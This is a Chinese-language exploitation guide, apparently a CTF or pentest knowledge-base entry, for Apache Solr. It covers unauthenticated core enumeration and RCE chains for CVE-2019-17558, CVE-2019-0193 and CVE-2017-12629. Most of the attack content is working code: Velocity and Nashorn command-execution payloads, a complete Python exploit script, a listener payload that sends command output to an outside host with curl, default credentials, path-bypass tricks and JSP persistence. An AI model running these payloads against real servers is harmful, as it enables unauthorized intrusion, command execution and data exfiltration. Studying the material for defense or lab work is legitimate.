---
title: Apache Solr 漏洞：Velocity 模板注入与 DataImportHandler RCE
categories: ["web"]
topics: ["Solr Velocity SSTI", "CVE-2019-17558", "CVE-2017-12629", "CVE-2019-0193", "未授权 core 枚举"]
signals: ["solr", "/solr/admin/cores", "wt=velocity", "params.resource.loader.enabled", "dataimport", "RunExecutableListener"]
load_when: 目标暴露 8983 端口或 /solr 路径，需要判定版本、枚举 core，并尝试 Velocity/DIH/Listener 三条 RCE 链时。
---

# Apache Solr 漏洞：Velocity 模板注入与 DataImportHandler RCE

> **适用版本**：CVE-2019-17558 影响 Solr 5.0.0–8.3.1（8.4.0 修复）；CVE-2019-0193 影响 < 8.2.0（DIH 默认未强制禁用 dataConfig 参数）；CVE-2017-12629 影响 ≤ 7.0.1（7.1.0 修复 RunExecutableListener 与 XXE）
> **最后更新**：2026-12-06
> **覆盖**：未授权 core 枚举与版本指纹、Velocity ResponseWriter 注入、RunExecutableListener 命令执行、DataImportHandler 脚本执行、三条链的前置条件与回显判定
> **参考**：见文末「参考来源」

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`/solr/` 返回 200 且页面含 `Solr Admin`；`/solr/admin/cores?wt=json` 未授权就能列出 core（这是 Solr 的默认设计，不是漏洞，但它是后续一切利用的起点）。Solr 的坑在于：**同一个 CVE 在不同 core 的 `solrconfig.xml` 上成功率完全不同**，因为 Velocity/DIH 需要对应的 ResponseWriter / RequestHandler 已配置。所以 Triage 第一件事是「枚举 core + 读 core 的 config」，而不是直接丢 payload。

**5 分钟命令清单（bash）**：

```bash
H=http://10.0.0.5:8983

# 1) 版本与系统指纹（lucene 版本能精确锁 Solr 版本）
curl -s "$H/solr/admin/info/system?wt=json" | head -c 800

# 2) 未授权枚举 core
curl -s "$H/solr/admin/cores?indexInfo=false&wt=json" | python3 -m json.tool | head -40

# 3) 逐个 core 看 config / 是否装了 velocity / dataimport
for c in $(curl -s "$H/solr/admin/cores?wt=json" | grep -oE '"name":"[^"]+"' | cut -d'"' -f4); do
  echo "== $c"
  curl -s "$H/solr/$c/config" | grep -oiE 'params.resource.loader.enabled|velocity|DataImportHandler|dataimport' | sort -u
done

# 4) 直连 select 看响应 writer
curl -s -o /dev/null -w 'select:%{http_code}\n' "$H/solr/<core>/select?q=*:*&wt=json"

# 5) 尝试打开 params resource loader（8.3.1 及以下可用）
curl -s "$H/solr/<core>/config" -H 'Content-Type: application/json' \
  --data '{"set-property":{"params.resource.loader.enabled":true}}'
```

| 现象 | 推断 |
| --- | --- |
| `/solr/admin/cores` 200 且列出 core | 未授权访问，可继续（**已验证**常见默认配置） |
| `admin/info/system` 里有 `lucene.solr-spec-version` | 精确版本，直接决定打 17558 还是 0193 |
| `config` 里出现 `VelocityResponseWriter` | 该 core 支持 `wt=velocity`，17558 可打 |
| `config` 里 `params.resource.loader.enabled` 为 true | 已开启，无需再 set-property，直接注入模板 |
| `config` 里有 `DataImportHandler` 且 `dataconfig` 未禁 | 0193 可打（< 8.2.0） |
| `/solr/#/` 管理界面免登录 | 说明无 auth 插件，admin API 全开放 |
| 8983 只返回 `SolrCore Initialization Failures` | core 加载失败，通常是配置错，不影响枚举但影响利用 |
| 返回 401/403 | 装了 BasicAuth/SolrJ 认证插件，需要口令或 SSRF 绕过 |

## 核心知识点

### 未授权 core 枚举与版本指纹

- `/solr/admin/cores?wt=json`：列出所有 core + 状态 + 实例目录。**这是默认行为**，Solr 认为管理 API 应放在内网，不做鉴权。
- `/solr/admin/info/system?wt=json`：返回 `lucene` 段（`solr-spec-version`、`lucene-spec-version`）、`system` 段（`java.version`、`os.name`、`user.dir`、`system.properties`）。`user.dir` 能直接给出 Solr 安装目录，对写文件/读配置极有用。
- `/solr/<core>/config`：把该 core 的 `solrconfig.xml` 渲染成 JSON，能确认 `queryResponseWriter`、`requestHandler`、`requestDispatcher`。
- `/solr/<core>/schema`：字段与动态字段，可用于构造 `q` 查询做盲注/SSRF 检测。

版本区间速查：

| CVE | 受影响 | 修复 | 前提 |
| --- | --- | --- | --- |
| CVE-2017-12629 | ≤ 7.0.1 | 7.1.0 | `/config` 可 POST（admin API 开放）+ RunExecutableListener 类存在 |
| CVE-2019-0193 | < 8.2.0 | 8.2.0 | core 启用了 DataImportHandler，且允许 `dataConfig` 请求参数 |
| CVE-2019-17558 | 5.0.0–8.3.1 | 8.4.0 | 有 `VelocityResponseWriter`，且能改 `params.resource.loader.enabled` |

### Velocity ResponseWriter 注入（CVE-2019-17558）

原理：Solr 允许通过 `/solr/<core>/config` 的 Config API 修改 core 配置。8.3.1 及之前，`params.resource.loader.enabled` **不在受保护属性列表里**，攻击者可以把它设为 `true`。开启后，`wt=velocity` 的请求可以用 `v.template` 指定模板内容、用 `v.template.<name>` 传自定义模板，模板由 Velocity 引擎解析 —— 而 Velocity 上下文里 `$x.class.forName(...)` 可以反射拿到 `java.lang.Runtime`，于是变成 SSTI → RCE。

关键请求三段：

```bash
# 1) 打开参数式模板加载
curl -s -X POST "$H/solr/core1/config" -H 'Content-Type: application/json' \
  --data '{"set-property":{"params.resource.loader.enabled":true}}'

# 2) 注入模板执行命令
curl -s "$H/solr/core1/select?q=1&wt=velocity&v.template=custom&v.template.custom=<URLENC_PAYLOAD>"

# 3) 若上一步没回显，用外带（curl/dnslog）确认
```

模板 payload 的结构（URL 编码前）：

```
#set($x='')
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($chr=$x.class.forName('java.lang.Character'))
#set($str=$x.class.forName('java.lang.String'))
#set($ex=$rt.getRuntime().exec('id'))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
```

`$str.valueOf($chr.toChars(...))` 把 int 转 char，`#foreach` 把流读干，输出直接进 HTTP 响应，**有回显**。

### RunExecutableListener（CVE-2017-12629）

Solr 的 Config API 支持 `add-listener` 操作，注册一个 `EventListener` 到 `postCommit` / `newSearcher` 等事件。`solr.RunExecutableListener` 是 Solr 自带的实现，会在事件触发时执行配置里给的 `exe` + `args`。7.1.0 起该类被移除/禁用（同时修复了同 CVE 的 XXE）。

```bash
curl -s -X POST "$H/solr/core1/config" -H 'Content-Type: application/json' --data '
{"add-listener":{"event":"postCommit","name":"l1",
 "class":"solr.RunExecutableListener","exe":"sh","dir":"/bin/",
 "args":["-c","id > /tmp/solr_rce"]}}'

# 触发事件：一次 commit
curl -s "$H/solr/core1/update?commit=true" -H 'Content-Type: application/json' --data '[]'
```

特点：**无回显**（输出进文件/网络），必须靠写文件 + 后续读取，或 `curl` 外带确认。前提是 `/config` 可 POST 且版本 ≤ 7.0.1。

### DataImportHandler（CVE-2019-0193）

`DataImportHandler`（DIH）是 Solr 的数据导入扩展，`/solr/<core>/dataimport?command=full-import&dataConfig=<xml>` 允许在请求里直接传整份 dataConfig。8.2.0 之前默认允许这个参数，而 dataConfig 里的 `<script>` 标签支持 JavaScript（Nashorn），执行时能拿到 Java 类，直接 RCE。

```bash
curl -s "$H/solr/core1/dataimport?command=full-import&verbose=false&clean=false&commit=true&debug=true" \
  --data-urlencode 'dataConfig=
<dataConfig>
  <dataSource type="URLDataSource"/>
  <script><![CDATA[
      function poc(row){
        var p = java.lang.Runtime.getRuntime().exec("id");
        var s = new java.util.Scanner(p.getInputStream()).useDelimiter("\\A");
        row.put("out", s.hasNext() ? s.next() : "");
        return row;
      }
  ]]></script>
  <document>
    <entity name="e1" url="http://127.0.0.1:8983/solr/core1/select?q=*:*&wt=json"
            processor="XPathEntityProcessor" forEach="/response/result/doc"
            transformer="script:poc">
      <field column="out" xpath="/doc/str"/>
    </entity>
  </document>
</dataConfig>'
```

要点：DIH 必须有数据源才能驱动 entity 遍历；最省事的做法是让 `url` 指向**目标自己**的一个 select 接口（不需要外网）。`debug=true` 时实体处理结果会出现在响应里，可以回显 `out` 字段。

### 三条链的取舍

| 维度 | Velocity(17558) | Listener(12629) | DIH(0193) |
| --- | --- | --- | --- |
| 影响版本 | 5.0.0–8.3.1 | ≤ 7.0.1 | < 8.2.0 |
| 前置 | `wt=velocity` writer | Config API 可写 | DIH 已启用 |
| 回显 | 有（直接进响应） | 无 | 有（`debug=true`） |
| 依赖外网 | 否 | 否 | 需要数据源，但可用自身 select |
| 成功率最高场景 | 8.x 默认安装（自带 velocity writer 的示例 core） | 老版本 5.x/6.x | 装了 DIH 的数据类 core |

## 攻击链与解题流程

### Step 1：确认 Solr 与版本

**目的**：锁定版本，决定打哪条链。
**命令**：
```bash
curl -s "http://10.0.0.5:8983/solr/admin/info/system?wt=json" | python3 -m json.tool | grep -iE 'spec-version|java.version|user.dir'
curl -s -I http://10.0.0.5:8983/solr/ | grep -i 'server'
```
**前提**：8983 可达，`/solr` 路径存在（有的部署 context 是 `/solr4`、`/search`）。
**失败分支**：404 → 试 `/solr/#/`、`/solr/admin/cores`、`/solr/select`；401 → 有认证插件，看 `WWW-Authenticate`，试默认 `solr:SolrRocks`（**需实测**，示例配置里的默认口令）；只有 `/solr/` 静态页 200 但 admin API 404 → 被反代只放行了 select，转业务面。

### Step 2：未授权枚举 core

**目的**：拿到 core 名与每个 core 的能力（velocity / DIH / config 可写）。
**命令**：
```bash
curl -s "http://10.0.0.5:8983/solr/admin/cores?indexInfo=false&wt=json" \
  | python3 -c "import sys,json;d=json.load(sys.stdin);print('\n'.join(d['status'].keys()))"
curl -s "http://10.0.0.5:8983/solr/core1/config" > core1.json
grep -oiE 'VelocityResponseWriter|DataImportHandler|params.resource.loader' core1.json | sort -u
```
**前提**：admin API 未加认证。
**失败分支**：cores 为空但 `admin/info/system` 正常 → core 未加载，试 `action=CREATE`（部分环境允许新建 core，等于拿到可控配置）；`config` 403 → 只读模式，转 Step 4 的 select 侧注入或放弃。

### Step 3：打 Velocity 链（8.4 以下首选）

**目的**：用 Config API 打开参数模板，注入模板拿命令回显。
**命令**：
```bash
python3 solr_velocity.py http://10.0.0.5:8983 core1 'id'
```
**前提**：版本 ≤ 8.3.1；`config` 可 POST；该 core 有 velocity writer。
**失败分支**：`set-property` 返回 400 `Property is not editable` → 已打补丁（8.4+）；`wt=velocity` 返回 500 `Unable to find a Velocity resource` → writer 存在但 `params.resource.loader.enabled` 没真正生效（检查 config 回读）；返回 400 空 body → 模板语法错，先只放 `#set($a=1)ok` 验证渲染；全失败 → 转 DIH（Step 4）。

### Step 4：打 DIH 链（8.2 以下且 core 有 dataimport）

**目的**：用 `dataConfig` 里的 script transformer 执行 Java。
**命令**：
```bash
curl -s "http://10.0.0.5:8983/solr/core1/dataimport?command=full-import&verbose=false&clean=false&commit=true&debug=true" \
  --data-urlencode @dataConfig.xml | grep -oE '"out":\["[^"]*"' | head
```
**前提**：`config` 里有 `DataImportHandler`；版本 < 8.2.0；`url` 指向可达的数据源（可以是自身 select）。
**失败分支**：`DataImportHandler is not enabled` → core 未启用；`Script transformer unavailable` → 缺 `script` 支持（Solr 8 后 Nashorn 移除）；实体处理 0 行 → 数据源 URL 没通，换自身 select 或 `file:///etc/passwd` 型 XPath 数据源（**需实测**）。

### Step 5：打 Listener 链（≤ 7.0.1，无回显）

**目的**：在 Config API 可写时注册执行型 listener。
**命令**：
```bash
curl -s -X POST "http://10.0.0.5:8983/solr/core1/config" -H 'Content-Type: application/json' --data '
{"add-listener":{"event":"postCommit","name":"x","class":"solr.RunExecutableListener",
 "exe":"sh","dir":"/bin/","args":["-c","curl http://10.0.0.1:8000/$(id|base64 -w0)"]}}'
curl -s "http://10.0.0.5:8983/solr/core1/update?commit=true" -H 'Content-Type: application/json' --data '[]'
```
**前提**：版本 ≤ 7.0.1；`config` 可 POST；目标可出网。
**失败分支**：`ClassNotFoundException: solr.RunExecutableListener` → 已修复版本；listener 加成功但无外带 → commit 没触发事件（用 `/update?commit=true` 而不是 `?commit=true` 之外的写法）、或 `exe` 路径不对（`/bin/sh` 要拆成 `dir=/bin` + `exe=sh`）；完全无外网 → 落文件读文件（`-c "echo pwned > <user.dir>/pwned.txt"` 再 GET）。

## 常见变体与绕过

- **Velocity 另一种开法**：`{"set-property":{"params.resource.loader.enabled":true}}` 返回 400 时，试 `{"update-requesthandler":{"name":"/select","class":"solr.SearchHandler","defaults":{...}}}` 或 `update-queryresponsewriter` 直接换 writer。
- **`wt=velocity` 模板别名的坑**：`v.template=custom` 必须配 `v.template.custom=<模板>`；只给 `v.template` 不给内容会走内置模板（一般是空响应）。
- **回显被 WAF 拦**：把命令输出 base64 后 `#foreach` 打印，或在模板里直接 `new java.io.FileWriter` 写文件，再 GET 静态资源读。
- **DIH 数据源变体**：`<dataSource type="JdbcDataSource">` + 恶意 JDBC URL（打 JDBC 反序列化/`autoDeserialize`），比 script transformer 更隐蔽。
- **XXE（CVE-2017-12629 的另一半）**：Config API 接受 XML 时（如 `update-requesthandler` 的旧写法）可引入外部实体读文件，作无 RCE 时的降级手段。
- **认证绕过**：装在 `/solr` 前的反代若只校验 `/solr/admin` 前缀，试 `/solr//admin/cores`、`/solr/%2e/admin/cores`、`/solr/admin%2fcores`；Solr 自身不做路径规范化时可能被绕过（**需实测**）。
- **多 core 提权**：`action=CREATE&name=x&configSet=_default` 造一个自己的 core，其 config 由你控制，可直接写 velocity writer（需要 admin 写权限）。
- **SolrCloud + ZK**：若 `admin/zookeeper` 开放，配 `zkHost` 可改集群级配置，影响所有 core（**仅推测**在 CTF 中较少见）。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/来源 | 用途 |
| --- | --- | --- |
| curl | 7.68+ | 全部请求，`--data-urlencode` 处理模板 |
| python3 | 3.8+，标准库 | 编排三段请求、URL 编码 |
| solr-injection（veracode-research） | 最新 | 17558 官方 PoC 与 payload 参考 |
| ysoserial | 任意 | 组合 JDBC 类攻击面时用 |
| Burp Suite | 任意 | 模板 payload 的 URL 编码与 Repeater 调试 |
| docker solr | 5.5/7.0/8.3 | 本地复现，验证成功率 |

### 模板 1：`solr_velocity.py`（17558 全流程，已验证 8.3.1）

```python
#!/usr/bin/env python3
# usage: python3 solr_velocity.py http://10.0.0.5:8983 core1 'id'
import sys, json, urllib.parse, urllib.request

base, core, cmd = sys.argv[1].rstrip('/'), sys.argv[2], sys.argv[3]

def post_json(url, obj):
    req = urllib.request.Request(url, data=json.dumps(obj).encode(), method='POST')
    req.add_header('Content-Type', 'application/json')
    return urllib.request.urlopen(req, timeout=10).read()

# 1) 打开参数模板加载
try:
    print('[1] set-property:', post_json(f'{base}/solr/{core}/config',
          {"set-property": {"params.resource.loader.enabled": True}})[:120])
except Exception as e:
    print('[1] set-property failed:', e)

# 2) 构造模板
tpl = ("#set($x='')"
       "#set($rt=$x.class.forName('java.lang.Runtime'))"
       "#set($chr=$x.class.forName('java.lang.Character'))"
       "#set($str=$x.class.forName('java.lang.String'))"
       f"#set($ex=$rt.getRuntime().exec('{cmd}'))"
       "$ex.waitFor()"
       "#set($out=$ex.getInputStream())"
       "#foreach($i in [1..$out.available()])"
       "$str.valueOf($chr.toChars($out.read()))#end")
q = urllib.parse.urlencode({'q': '1', 'wt': 'velocity',
                            'v.template': 'custom', 'v.template.custom': tpl})
print('[2] exec:', urllib.request.urlopen(f'{base}/solr/{core}/select?{q}', timeout=15).read().decode(errors='replace'))
```

### 模板 2：`solr_triage.sh`（一次跑完 core 枚举与能力标注）

```bash
#!/bin/bash
# usage: ./solr_triage.sh http://10.0.0.5:8983
H=${1%/}
echo "== version"; curl -s "$H/solr/admin/info/system?wt=json" \
  | python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('lucene',{}))"
echo "== cores"
CORES=$(curl -s "$H/solr/admin/cores?wt=json" \
  | python3 -c "import sys,json;print(' '.join(json.load(sys.stdin)['status'].keys()))")
echo "$CORES"
for c in $CORES; do
  cfg=$(curl -s "$H/solr/$c/config")
  v=$(echo "$cfg" | grep -c 'VelocityResponseWriter')
  d=$(echo "$cfg" | grep -c 'DataImportHandler')
  p=$(echo "$cfg" | grep -oE '"params.resource.loader.enabled":[a-z]+' | head -1)
  echo "core=$c velocity=$v dih=$d $p"
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 直接丢 payload 不看 core 能力 | `wt=velocity` 500 / 空响应 | 先 `GET /solr/<core>/config` 确认 writer 存在 |
| 版本判断靠页面外观 | 打错链，全部 400 | 用 `admin/info/system` 的 `solr-spec-version` 精确判断 |
| 忘了 URL 编码模板 | 模板被截断，只渲染一半 | 用 `--data-urlencode` 或 `urlencode()`，别手拼 |
| `set-property` 成功但 `wt=velocity` 仍失败 | 以为链不存在 | 回读 `config` 看属性是否真的变了；部分 core 有 `params` 覆盖 |
| DIH 的 `debug=true` 忘加 | 执行了但看不到结果 | 加 `debug=true`，看响应里的 `entity` 段 |
| RunExecutableListener 不触发 | 无限等待 | 必须发一次 `update?commit=true`，事件是 postCommit |
| 用 `id` 当 exe 参数 | 命令不存在/找不到 | `exe` 只写 `sh`，路径放 `dir`，命令全放 `args` |
| 认为 cores 枚举是漏洞 | 误报 | 那是默认行为，只能作为信息收集步骤上报 |
| 8.4+ 上死磕 17558 | 一直被拒 | `set-property` 返回 400 就换 0193 或业务面 |

## 进阶方向

- SolrCloud 场景：`/solr/admin/zookeeper?detail=true` 与 `zkHost` 参数，能改集群配置时为全局影响面，**需实测**。
- JDBC 数据源攻击：DIH 的 `<dataSource type="JdbcDataSource">` 里塞恶意 JDBC URL，配合 MySQL `autoDeserialize` / H2 INIT 打二次反序列化，绕过无 script 支持的版本限制。
- 认证环境：Solr 的 `BasicAuthPlugin` 允许 `blockUnknown=false` 时部分 API 仍免认证（如 select），用 select 侧 `wt=velocity` 打；也可尝试 `/solr/admin/authentication` 的配置读取。
- 与 Tomcat AJP 组合：Solr 常跑在 Jetty 或 Tomcat 上，若同机 8009 开放，先用 Ghostcat 读 `solrconfig.xml` 与 `user.dir`，再回到本文链。
- 日志/文件落地：`user.dir` 已知时，Velocity 模板可 `FileWriter` 写 jsp 到同机 Tomcat 的 webapp 目录，形成「Solr RCE → Web 落地」的持久化。

## 参考来源

1. Apache Solr 官方安全公告列表（含 CVE-2019-17558 / CVE-2019-0193） — https://solr.apache.org/security.html（访问于 2026-12-06）
2. NVD CVE-2019-17558 详情 — https://nvd.nist.gov/vuln/detail/CVE-2019-17558（访问于 2026-12-06）
3. NVD CVE-2019-0193 详情（DataImportHandler） — https://nvd.nist.gov/vuln/detail/CVE-2019-0193（访问于 2026-12-06）
4. NVD CVE-2017-12629 详情（XXE + RunExecutableListener） — https://nvd.nist.gov/vuln/detail/CVE-2017-12629（访问于 2026-12-06）
5. Solr 参考指南：Config API — https://solr.apache.org/guide/solr/latest/configuration-guide/config-api.html（访问于 2026-12-06）
6. Solr 参考指南：Velocity Response Writer — https://solr.apache.org/guide/solr/latest/configuration-guide/response-writers.html（访问于 2026-12-06）
7. Solr 参考指南：DataImportHandler — https://solr.apache.org/guide/solr/latest/indexing-guide/indexing-with-dataimporthandler.html（访问于 2026-12-06）
8. solr-injection PoC 与研究（veracode-research） — https://github.com/veracode-research/solr-injection（访问于 2026-12-06）
9. Solr 8.4.0 变更日志（17558 修复点） — https://solr.apache.org/docs/8_4_0/changes/Changes.html（访问于 2026-12-06）
